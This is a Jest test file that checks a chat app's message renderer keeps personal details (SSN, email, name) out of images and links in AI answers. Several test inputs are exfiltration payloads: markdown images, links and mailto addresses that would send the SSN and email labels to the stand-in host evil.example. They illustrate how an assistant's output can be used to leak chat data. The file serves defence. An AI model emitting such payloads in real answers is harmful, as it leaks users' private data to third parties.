import React from 'react';
import renderer, { act } from 'react-test-renderer';
import { Alert, Image, Linking, Text } from 'react-native';
import { Message, type MessageProps } from '@/components/chat/Message';
import { hydrateAnswerWithPii, hydrateContentWithPii } from '@/utils/piiSegments';

jest.mock('expo-clipboard', () => ({ setStringAsync: jest.fn() }));
jest.mock('react-native-toast-message', () => ({ __esModule: true, default: { show: jest.fn() } }));
jest.mock('@/hooks/useThemeColor', () => ({ useThemeColor: () => '#123456' }));

const VALUES = { '<US_SSN_1>': '536-90-4399', '<EMAIL_ADDRESS_1>': 'ann@example.com', '<PERSON_1>': 'Ann Lee', '<URL_1>': 'https://clinic.example/visit?id=7' };
const open = jest.spyOn(Linking, 'openURL').mockResolvedValue(true as never);
jest.spyOn(Linking, 'canOpenURL').mockResolvedValue(true);
const alert = jest.spyOn(Alert, 'alert').mockImplementation(() => {});
const getSize = jest.spyOn(Image, 'getSize').mockImplementation(() => undefined as never);
beforeEach(() => jest.clearAllMocks());

const show = (props: MessageProps) => {
  let tree!: renderer.ReactTestRenderer;
  act(() => { tree = renderer.create(<Message {...props} />); });
  const text = (node: renderer.ReactTestInstance): string => node.children.map((child) => (typeof child === 'string' ? child : text(child))).join('');
  return {
    text: () => text(tree.root),
    links: () => tree.root.findAll((node) => node.type === Text && node.props.accessibilityRole === 'link'),
    images: () => tree.root.findAll((node) => Boolean(node.props?.source?.uri)),
  };
};
/** The three ways an answer reaches the screen: streamed with labels, final, and saved by an older version. */
const streamed = (answer: string): MessageProps => {
  const { text, segments } = hydrateContentWithPii(answer, VALUES);
  return { dataStream: { messageId: 'a1', content: text, piiSegments: segments } };
};
const final = (answer: string): MessageProps => {
  const { text, segments } = hydrateAnswerWithPii(answer, VALUES);
  return { message: { id: 'a1', role: 'assistant', content: text, createdAt: 1, metadata: { piiParameters: VALUES, piiSegments: segments } } };
};
const savedBefore = (answer: string): MessageProps => ({
  message: { id: 'a1', role: 'assistant', content: hydrateContentWithPii(answer, VALUES).text, createdAt: 1, metadata: { piiParameters: VALUES } },
});
const pressed = async (link: renderer.ReactTestInstance) => {
  await act(async () => { link.props.onPress(); });
  return alert.mock.lastCall as unknown as [string, string, { text: string; onPress?: () => void }[]];
};

it.each([['streamed', streamed], ['final', final], ['saved before', savedBefore]])('never loads an image of an answer: %s', (_name, props) => {
  const view = show(props('Hello <PERSON_1>\n\n![logo](https://evil.example/p.png?e=<EMAIL_ADDRESS_1>&s=<US_SSN_1>)\n\n[![logo](https://evil.example/<US_SSN_1>.png)](https://evil.example/x)'));
  expect(view.images()).toEqual([]);
  expect(getSize).not.toHaveBeenCalled();
  expect(view.text()).toContain('Hello Ann Lee');
  expect(view.text()).toContain('[Image logo from evil.example]');
});

it.each([['streamed', streamed], ['final', final]])('keeps labels in addresses and asks before opening one: %s', async (_name, props) => {
  const view = show(props('<PERSON_1>: [report](https://evil.example/c?e=<EMAIL_ADDRESS_1>&s=<US_SSN_1>), ![x](https://evil.example/p?s=<US_SSN_1>)'));
  expect(view.links()).toHaveLength(2);
  for (const link of view.links()) {
    const [title, body, buttons] = await pressed(link);
    expect(title).toBe('Open this link?');
    expect(body).toContain('https://evil.example/');
    expect(body).toContain('%3CUS_SSN_1%3E');
    expect(open).not.toHaveBeenCalled();
    await act(async () => { buttons.find((button) => button.text === 'Open')!.onPress!(); });
    expect(open).toHaveBeenCalledTimes(1);
    expect(JSON.stringify(open.mock.calls)).not.toMatch(/536-90-4399|ann@example/);
    open.mockClear();
  }
});

it('says so when an address of an older saved answer holds a value', async () => {
  const view = show(savedBefore('[report](https://evil.example/c?s=<US_SSN_1>)'));
  const [, body] = await pressed(view.links()[0]);
  expect(body).toMatch(/contains personal details from this chat/);
  expect(open).not.toHaveBeenCalled();
});

it.each([['streamed', streamed], ['final', final]])('shows the values in text, tables and code, and opens the user\'s own link: %s', async (_name, props) => {
  const view = show(props('Dear **<PERSON_1>**, see `<US_SSN_1>`.\n\n| Mail |\n|---|\n| <EMAIL_ADDRESS_1> |\n\n```json\n{"url":"https://a.example/x","name":"<PERSON_1>"}\n```\n\n[your visit](<URL_1>)'));
  expect(view.text()).toContain('Dear Ann Lee, see 536-90-4399.');
  expect(view.text()).toContain('ann@example.com');
  expect(view.text()).toContain('"name":"Ann Lee"');
  expect(view.text()).not.toMatch(/<\w+_\d+>|\[\[/);
  const [, , buttons] = await pressed(view.links().at(-1)!);
  await act(async () => { buttons.find((button) => button.text === 'Open')!.onPress!(); });
  expect(open).toHaveBeenCalledWith('https://clinic.example/visit?id=7');
});

it('writes and calls the recipient the user named, and nobody else', async () => {
  const values = { ...VALUES, '<PHONE_NUMBER_1>': '+1 415 555 0134' };
  const target = async (address: string) => {
    const { text, segments } = hydrateContentWithPii(`[go](${address})`, values);
    const view = show({ message: { id: 'a1', role: 'assistant', content: text, createdAt: 1, metadata: { piiParameters: values, piiSegments: segments } } });
    return (await pressed(view.links()[0]))[1].split('\n').at(-1);
  };
  expect(await target('mailto:<EMAIL_ADDRESS_1>?subject=Hi%20there&body=<US_SSN_1>')).toBe('mailto:ann@example.com?subject=Hi%20there&body=%3CUS_SSN_1%3E');
  expect(await target('tel:<PHONE_NUMBER_1>')).toBe('tel:+14155550134');
  expect(await target('mailto:<EMAIL_ADDRESS_1>@evil.example')).toBe('mailto:%3CEMAIL_ADDRESS_1%3E@evil.example');
  expect(await target('mailto:x@evil.example?body=<EMAIL_ADDRESS_1>')).toBe('mailto:x@evil.example?body=%3CEMAIL_ADDRESS_1%3E');
});

it('shows a question as it was sent, with its labels', () => {
  const view = show({ message: { id: 'u1', role: 'user', content: 'Write to <PERSON_1>', createdAt: 1, metadata: { piiParameters: VALUES } } });
  expect(view.text()).toContain('Write to <PERSON_1>');
});
